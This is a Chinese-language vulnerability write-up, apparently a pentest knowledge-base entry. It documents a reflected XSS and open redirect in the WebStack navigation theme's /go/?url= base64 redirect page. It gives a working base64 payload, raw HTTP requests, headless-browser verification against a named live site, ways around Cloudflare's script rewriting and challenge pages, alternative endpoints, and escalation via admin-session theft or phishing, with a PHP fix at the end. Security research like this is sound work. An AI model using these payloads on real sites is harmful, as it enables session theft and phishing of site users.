# WebStack 导航站 /go/?url=<base64> 属性逃逸反射型 XSS

## 一句话
/go/ 中间页只做 `base64_decode()`，不做 HTML 实体编码，把结果原样塞进
`<meta http-equiv="refresh" content="0.1;url=...">`。用 `"` 闭合 content 属性即可注入任意标签/JS，
无需认证、浏览器访问即触发（反射型）。

## 前置条件
- 目标使用 WebStack 系导航主题（Hugo 版 / WordPress 版都有此中间页；WP 版实测 WebStack-1.1620）。
- `/go/` 路由公开可达，无需登录。
- 前端有 Cloudflare 时，Rocket Loader 只改写 `<script>` 的类型；用 `<svg onload>` 可以绕开这类改写，取证更稳。
- 只需要一个「受害者点开链接」的动作，无服务端状态。

## 数据流（本目标）
```
GET /go/?url=<base64>                     # 用户可控
  → base64_decode($_GET['url'])           # 只解码
  → <meta http-equiv="refresh" content="0.1;url=" . $decoded . "">   # 无 htmlspecialchars
  → 浏览器解析：content 属性被 " 截断，后续字节进入 HTML 标签上下文
```

## Step 1：确认 sink（顺手也是开放重定向）
```
GET /go/?url=aHR0cHM6Ly9leGFtcGxlLm9yZy8= HTTP/2
Host: <HOST>
```
返回 200，正文含：
```html
<meta http-equiv="refresh" content="0.1;url=https://example.org/">
```
`aHR0cHM6Ly9leGFtcGxlLm9yZy8=` = `https://example.org/`，外部域名原样进跳转载荷 → 无域名白名单。
（这一层单独算开放重定向，低危；见 KB「WebStack 主题导航站 /go/?url= 任意 URL 跳转」。）

## Step 2：闭合属性，注入标签
payload（明文）：
```
javascript:void(0)"><svg onload="document.title='PWNED__'+document.domain">
```
解释：`javascript:void(0)` 只是让 meta refresh 行为无害，真正的武器是之后那个 `">` 闭合 content 属性。

base64（**加号必须 URL 编码成 %2B，否则被当成空格**）：
```
amF2YXNjcmlwdDp2b2lkKDApIj48c3ZnIG9ubG9hZD0iZG9jdW1lbnQudGl0bGU9J1BXTkVEX18nK2RvY3VtZW50LmRvbWFpbiI%2B
```
请求：
```
GET /go/?url=amF2YXNjcmlwdDp2b2lkKDApIj48c3ZnIG9ubG9hZD0iZG9jdW1lbnQudGl0bGU9J1BXTkVEX18nK2RvY3VtZW50LmRvbWFpbiI%2B HTTP/2
Host: <HOST>
```
响应 200（server: cloudflare, content-type: text/html），关键片段：
```html
<meta http-equiv="refresh" content="0.1;url=javascript:void(0)"><script src="/cdn-cgi/scripts/7d0fa10a/cloudflare-static/rocket-loader.min.js" ...></script><svg onload="document.title='PWNED__'+document.domain">">
```
`<svg>` 已落在 meta 标签之外，`onload` 是合法属性 → 引号闭合 + 标签注入成功。
注意 Cloudflare 会把中间那个 `<script>` 改写成 `type="...-|49"` 之类使其不执行；不要用 `<script>` 做判据，
`<svg onload>` / `<img src=x onerror=...>` / `<details open ontoggle=...>` 都不受影响。

## Step 3：证明同源执行（必做，别停在「响应里有我的字符串」）
```bash
chromium --headless=new --no-sandbox --no-proxy-server --virtual-time-budget=4000 \
  --export-dom "https://<HOST>/go/?url=amF2YXNjcmlwdDp2b2lkKDApIj48c3ZnIG9ubG9hZD0iZG9jdW1lbnQudGl0bGU9J1BXTkVEX18nK2RvY3VtZW50LmRvbWFpbiI%2B" \
  | grep -o '<title>[^<]*</title>'
```
输出：`<title>__PWNED__nav.evvcv.com</title>`（站点自身的 scrollMSG 脚本每 ~200ms 轮转标题，
说明它读到的是我们注入脚本写进 document.title 的值 → 任意 JS 在**导航站源内**执行）。
用 Playwright 等价写法也行：`page.goto(url); page.title()`。

## 判据
1. 响应中 `content="0.1;url=` 之后出现我们的 `"` 与注入标签（反射成功）。
2. headless DOM 的 `<title>` 变成 payload 设定的值（执行成功）。
   只满足 1 不满足 2 = 有转义/有 CSP，不能算 XSS。

## 阴性 / 失败排查
- **引号变 `&quot;`**：服务端上了 `htmlspecialchars($url, ENT_QUOTES)` → 该版本已修，换单引号/无引号变体确认后收手。
- **注入标签出现但 onload 不触发**：CSP `script-src` 无 `unsafe-inline` 会拦内联事件；此时只能算「HTML 注入」，可降级为钓鱼/页面篡改，或用 `<meta http-equiv=refresh>` 二次注入链。
- **响应 403/挑战页**：Cloudflare 的 JS challenge / Managed Challenge；用真实浏览器 UA + 走 headless 浏览器（不要裸 curl 判死），或低频直连。
- **base64 里的 `+` 丢了**：URL 中未编码的 `+` 变空格，解码失败 → 一定 `urllib.parse.quote(safe='')`。
- **`/go/?url=` 404**：换 `/go?url=`、`/jump/?url=`、`/out/?url=`；有些主题用明文 url 参数（直接 `"><svg onload=...>`）或双重 base64。
- **meta 被替换成站内页**：有白名单（此时重定向那层也不成立），但**不影响 XSS**——XSS 只看引号是否被转义，白名单是另一层逻辑，别把两者判据混在一起。

## 影响与边界
- 反射型，需要诱导点击；URL 前半段是受信任的导航站域名，钓鱼转化率高。
- 同源可读非 HttpOnly Cookie、改页面内容、伪造登录表单、调用该源下的接口。
- 与主业务站（如电商/商城）非同栈（本例导航站为独立 WordPress，主站为 Vike+Telefunc+better-auth），**不共享会话**，
  因此不能直接读出主站订单/兑换凭证；升级路径是「拿导航站管理员会话」或「钓鱼拿主站凭据」。
- 严重度定为 medium：由低危开放重定向升级而来，反射型 + 需交互 + 跨栈无直接数据面。

## 修复
```php
$url = base64_decode($_GET['url'] ?? '');
if (!preg_match('#^https?://#i', $url)) { $url = '/'; }        // scheme 白名单
$url = htmlspecialchars($url, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8'); // 属性上下文转义
echo '<meta http-equiv="refresh" content="0.1;url=' . $url . '">';
```
更稳的做法：不用 meta refresh，改 302 `Location:`，从根上消除 HTML 上下文。